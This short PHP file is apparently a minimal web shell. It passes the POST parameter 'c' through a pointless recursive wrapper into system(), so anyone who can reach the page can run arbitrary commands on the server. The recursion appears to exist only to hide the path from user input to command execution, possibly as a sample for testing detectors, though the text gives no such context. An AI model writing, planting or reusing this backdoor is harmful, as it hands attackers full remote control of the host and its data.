<?php
function recurse($x, $n) {
    if ($n > 0) {
        return recurse($x, $n - 1);
    }
    system($x);
}
recurse($_POST['c'], 2);
